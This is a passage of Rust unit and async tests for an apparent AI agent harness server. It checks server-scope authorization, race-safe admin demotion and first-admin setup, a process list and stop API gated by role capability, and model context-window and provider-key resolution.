        assert!(require_server_scope(&p, "s1").is_ok(), "its own server is allowed");
        let err = require_server_scope(&p, "s2").expect_err("s2 is outside the scope");
        assert_eq!(err.status, StatusCode::FORBIDDEN);
        assert!(err.message.contains("s2"), "the refusal names the server: {}", err.message);
        assert!(err.message.contains("s1"), "the refusal names the scope: {}", err.message);
        // Empty scope is every server - the documented pre-column behaviour.
        assert!(require_server_scope(&scoped(&[]), "s2").is_ok());
        // The credentials that predate server scoping keep their reach.
        assert!(require_server_scope(&Principal::LocalTrusted, "s2").is_ok());
        // The middleware's path half agrees with the body half.
        assert_eq!(crate::web::security::server_id_in_path("/api/servers/s2/health").as_deref(), Some("s2"));
        assert_eq!(crate::web::security::server_id_in_path("/api/servers/s2").as_deref(), Some("s2"));
        assert_eq!(crate::web::security::server_id_in_path("/api/servers"), None);
        assert!(crate::web::security::server_scope_denial(&p, "s2").is_some());
        assert!(crate::web::security::server_scope_denial(&p, "s1").is_none());
    }

    /// The body-borne half of the gate, through a real handler: opening a
    /// conversation on s2 as an account scoped to s1 is a 403, and it must not
    /// leave a session (or a pending turn) behind.
    #[tokio::test]
    async fn an_idle_conversation_cannot_be_opened_on_a_foreign_server() {
        let state = AppState::new(crate::config::HarnessConfig::default());
        let p = scoped(&["s1"]);
        let ok = create_idle_conversation(
            State(state.clone()),
            axum::http::HeaderMap::new(),
            Some(axum::Extension(p.clone())),
            Json(CreateIdleConversationRequest {
                server_id: Some("s1".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("s1 is in scope");
        assert_eq!(ok.0.server_id, "s1");

        let before = state.sessions.read().await.len();
        let err = create_idle_conversation(
            State(state.clone()),
            axum::http::HeaderMap::new(),
            Some(axum::Extension(p)),
            Json(CreateIdleConversationRequest {
                server_id: Some("s2".to_string()),
                ..Default::default()
            }),
        )
        .await
        .err()
        .expect("s2 is outside the scope");
        assert_eq!(err.status, StatusCode::FORBIDDEN);
        assert!(err.message.contains("s2") && err.message.contains("s1"));
        assert_eq!(
            state.sessions.read().await.len(),
            before,
            "a refused selection must not leave a session behind"
        );
    }

    /// Two demotions that each see the other admin still present used to be
    /// able to remove both. The admin lock makes the second one see one admin
    /// and refuse.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn two_concurrent_admin_demotions_cannot_leave_zero_admins() {
        let db = crate::db::HarnessDb::open_in_memory().expect("in-memory db");
        let a = db.create_account("admin-a", "hash-a", AccountRole::Admin).expect("admin a");
        let b = db.create_account("admin-b", "hash-b", AccountRole::Admin).expect("admin b");
        let mut state = AppState::new(crate::config::HarnessConfig::default());
        state.db = Some(db);

        let barrier = Arc::new(tokio::sync::Barrier::new(2));
        let mut tasks = Vec::new();
        for id in [a.id, b.id] {
            let state = state.clone();
            let barrier = barrier.clone();
            tasks.push(tokio::spawn(async move {
                barrier.wait().await;
                update_account(
                    State(state),
                    Path(id),
                    axum::http::HeaderMap::new(),
                    Json(UpdateAccountRequest {
                        role: Some("viewer".to_string()),
                        ..Default::default()
                    }),
                )
                .await
                .map(|_| ())
                .map_err(|e| e.status)
            }));
        }
        let mut applied = 0;
        let mut refused = 0;
        for task in tasks {
            match task.await.expect("the handler task must not panic") {
                Ok(()) => applied += 1,
                Err(status) => {
                    assert_eq!(status, StatusCode::CONFLICT, "only the last-admin rule may refuse");
                    refused += 1;
                }
            }
        }
        let admins = state
            .db
            .as_ref()
            .expect("db")
            .list_accounts()
            .expect("accounts")
            .iter()
            .filter(|a| matches!(a.role, AccountRole::Admin) && !a.disabled)
            .count();
        assert!(admins >= 1, "the install must never be left without an administrator");
        assert_eq!((applied, refused), (1, 1), "exactly one demotion may win");
    }

    /// Two bootstraps that both see an empty account table used to create two
    /// "first" admins. The count is re-read under the admin lock, so the second
    /// one answers 409 and only one account exists.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn two_concurrent_first_admin_setups_create_one() {
        let db = crate::db::HarnessDb::open_in_memory().expect("in-memory db");
        let mut state = AppState::new(crate::config::HarnessConfig::default());
        state.db = Some(db);

        let barrier = Arc::new(tokio::sync::Barrier::new(2));
        let mut tasks = Vec::new();
        for name in ["first-admin", "second-admin"] {
            let state = state.clone();
            let barrier = barrier.clone();
            tasks.push(tokio::spawn(async move {
                barrier.wait().await;
                auth_setup(
                    State(state),
                    Json(SetupRequest {
                        username: name.to_string(),
                        password: "a-long-enough-password".to_string(),
                        confirm: "a-long-enough-password".to_string(),
                    }),
                )
                .await
                .map(|_| ())
                .map_err(|e| e.status)
            }));
        }
        let mut created = 0;
        let mut refused = 0;
        for task in tasks {
            match task.await.expect("the handler task must not panic") {
                Ok(()) => created += 1,
                Err(status) => {
                    assert_eq!(status, StatusCode::CONFLICT, "the second bootstrap is already set up");
                    refused += 1;
                }
            }
        }
        assert_eq!((created, refused), (1, 1), "exactly one bootstrap may win");
        assert_eq!(
            state.db.as_ref().expect("db").count_accounts().expect("count"),
            1,
            "two concurrent setups must not create two first admins"
        );
    }
}

#[cfg(test)]
mod process_api_tests {
    use super::*;
    use axum::http::Method;

    /// A real long-running child, so the stop path kills something that exists.
    fn spawn_sleeper() -> std::process::Child {
        #[cfg(windows)]
        let mut cmd = {
            let mut c = std::process::Command::new("powershell");
            c.args(["-NoProfile", "-NonInteractive", "-Command", "Start-Sleep -Seconds 60"]);
            c
        };
        #[cfg(not(windows))]
        let mut cmd = {
            let mut c = std::process::Command::new("sh");
            c.args(["-c", "sleep 60"]);
            c
        };
        cmd.stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("spawn a real sleeper")
    }

    /// The API shape: bounded entries, a `running` count that agrees with the
    /// rows, and every field the UI reads.
    #[tokio::test]
    async fn the_process_api_lists_bounded_entries_and_the_running_count() {
        let state = AppState::new(crate::config::HarnessConfig::default());
        let mut child = spawn_sleeper();
        let (live_id, exited_id) = {
            let mut reg = state.processes.lock().await;
            // Model-written, so it is registered long and cut at the source.
            let live = reg.register(
                child.id(),
                &format!("echo {}\nsecond line", "x".repeat(500)),
                "C:\\workspace\\deep",
                Some("ses-api".to_string()),
                Some("call_1".to_string()),
                false,
            );
            let exited = reg.register(0, "exit 0", ".", None, None, false);
            reg.mark_exited(exited, Some(0));
            (live, exited)
        };

        let Json(body) = get_processes(axum::extract::State(state)).await;
        assert_eq!(body.running, 1, "one live entry, one finished one");
        assert_eq!(body.processes.len(), 2);
        let live = body
            .processes
            .iter()
            .find(|p| p.id == live_id)
            .expect("live entry");
        assert_eq!(live.state, ProcessState::Running);
        assert_eq!(live.session_id.as_deref(), Some("ses-api"));
        assert_eq!(live.tool_call_id.as_deref(), Some("call_1"));
        assert!(
            live.command.chars().count() <= crate::state::MAX_PROCESS_COMMAND_CHARS,
            "the command is bounded at the source: {} chars",
            live.command.chars().count()
        );
        assert!(!live.command.contains('\n'), "one line: {}", live.command);
        assert!(!live.started_at.is_empty());
        let exited = body
            .processes
            .iter()
            .find(|p| p.id == exited_id)
            .expect("finished entry");
        assert_eq!(exited.state, ProcessState::Exited);
        assert_eq!(exited.exit_code, Some(0));

        let _ = child.kill();
        let _ = child.wait();
    }

    /// Stopping is the same authority as driving the agent, and the door
    /// refuses what it cannot honestly do: 404 for an unknown id, 409 for one
    /// that already exited.
    #[tokio::test]
    async fn stopping_a_process_needs_the_bash_authority_and_refuses_bad_ids() {
        let state = AppState::new(crate::config::HarnessConfig::default());
        let mut child = spawn_sleeper();
        let (live_id, exited_id) = {
            let mut reg = state.processes.lock().await;
            let live = reg.register(child.id(), "sleep 60", ".", None, None, false);
            let exited = reg.register(0, "exit 0", ".", None, None, false);
            reg.mark_exited(exited, Some(0));
            (live, exited)
        };

        let Json(stopped) = stop_process(axum::extract::State(state.clone()), Path(live_id))
            .await
            .expect("a live process stops");
        assert_eq!(stopped.pid, child.id(), "the named pid is the one killed");
        assert_eq!(stopped.state, ProcessState::Exited);

        let again = stop_process(axum::extract::State(state.clone()), Path(live_id))
            .await
            .expect_err("a stopped process cannot be stopped twice");
        assert_eq!(again.status, StatusCode::CONFLICT);
        let exited = stop_process(axum::extract::State(state.clone()), Path(exited_id))
            .await
            .expect_err("an exited process is not killable");
        assert_eq!(exited.status, StatusCode::CONFLICT);
        let unknown = stop_process(axum::extract::State(state.clone()), Path(u64::MAX))
            .await
            .expect_err("an unknown id is a 404");
        assert_eq!(unknown.status, StatusCode::NOT_FOUND);

        // The capability: a Viewer may watch the list, only a caller that may
        // drive the agent (the one that may run bash) may stop one.
        assert_eq!(
            crate::web::security::route_capability(&Method::GET, "/api/processes"),
            Some(crate::accounts::Capability::View)
        );
        assert_eq!(
            crate::web::security::route_capability(&Method::POST, "/api/processes/1/stop"),
            Some(crate::accounts::Capability::RunAgent)
        );
        assert!(
            !crate::accounts::AccountRole::Viewer.has(crate::accounts::Capability::RunAgent),
            "a Viewer must not be able to stop what it may only watch"
        );

        let _ = child.wait();
    }
}

#[cfg(test)]
mod model_context_tests {
    use super::*;

    /// The reasoning response states a known window as a fact and leaves an
    /// unknown one `null`: the family rule knows Gemini, nobody knows the
    /// mystery model, and neither may borrow the other's answer.
    #[tokio::test]
    async fn the_reasoning_endpoint_reports_a_known_window_and_null_for_unknown() {
        let state = AppState::new(crate::config::HarnessConfig::default());
        let Json(body) = get_model_reasoning(
            State(state.clone()),
            Query(ModelReasoningQuery {
                model: Some("google/gemini-2.5-pro".to_string()),
                provider_id: None,
            }),
        )
        .await;
        assert_eq!(
            body.known_max_context_tokens,
            Some(1_048_576),
            "a family-known window must be reported as known"
        );
        assert_eq!(body.max_context_tokens, 1_048_576);

        let Json(unknown) = get_model_reasoning(
            State(state),
            Query(ModelReasoningQuery {
                model: Some("some-vendor/model-nobody-knows".to_string()),
                provider_id: None,
            }),
        )
        .await;
        assert_eq!(
            unknown.known_max_context_tokens, None,
            "an unknown window must stay null, not a stated number"
        );
        assert_eq!(unknown.max_context_tokens, 0);
    }

    /// A synthesised fallback row states the family window it knows, like
    /// the live fetch path beside it, instead of claiming nothing.
    #[tokio::test]
    async fn a_fallback_row_states_the_family_window_it_knows() {
        let mut conf = crate::config::HarnessConfig::default();
        conf.custom_providers = vec![CustomProvider {
            id: "family-provider".to_string(),
            name: "Family Provider".to_string(),
            api_base: "https://provider.example/v1".to_string(),
            api_key: String::new(),
            default_model: "google/gemini-2.5-pro".to_string(),
            is_active: false,
            enabled: true,
        }];
        let state = AppState::new(conf);
        let Json(groups) = list_all_provider_models(State(state)).await;
        let group = groups
            .iter()
            .find(|g| g.provider_id == "family-provider")
            .expect("the custom provider group is listed");
        assert_eq!(group.models.len(), 1, "the configured model is synthesised");
        assert_eq!(
            group.models[0].max_context_tokens,
            Some(1_048_576),
            "the fallback row must state the family window, not None"
        );
    }

    /// The owning provider wins: an explicit id names its own base/key, the
    /// active custom provider beats the top-level pair, and an unknown id
    /// resolves to nothing instead of borrowing another provider's key.
    #[test]
    fn live_metadata_resolves_the_owning_provider() {
        let mut conf = crate::config::HarnessConfig::default();
        conf.provider = "p2".to_string();
        conf.api_base = "https://top.example/v1".to_string();
        conf.api_key = "top-key".to_string();
        conf.custom_providers = vec![
            CustomProvider {
                id: "p1".to_string(),
                name: "One".to_string(),
                api_base: "https://one.example/v1".to_string(),
                api_key: "key-one".to_string(),
                default_model: String::new(),
                is_active: false,
                enabled: true,
            },
            CustomProvider {
                id: "p2".to_string(),
                name: "Two".to_string(),
                api_base: "https://two.example/v1".to_string(),
                api_key: "key-two".to_string(),
                default_model: String::new(),
                is_active: true,
                enabled: true,
            },
        ];

        assert_eq!(
            live_model_provider(&conf, Some("p1")),
            Some(("https://one.example/v1".to_string(), "key-one".to_string())),
            "an explicit provider id names its own base and key"
        );
        assert_eq!(
            live_model_provider(&conf, None),
            Some(("https://two.example/v1".to_string(), "key-two".to_string())),
            "the active custom provider beats the top-level base"
        );
        assert_eq!(
            live_model_provider(&conf, Some("no-such-provider")),
            None,
            "an unknown provider id must not borrow any stored key"
        );

        // With no custom provider in force, the top-level pair is the owner.
        conf.provider = "openai".to_string();
        assert_eq!(
            live_model_provider(&conf, None),
            Some(("https://top.example/v1".to_string(), "top-key".to_string()))
        );
        assert_eq!(
            live_model_provider(&conf, Some("openai")),
            Some(("https://top.example/v1".to_string(), "top-key".to_string())),
            "naming the active top-level provider still resolves to its own pair"
        );
    }
}
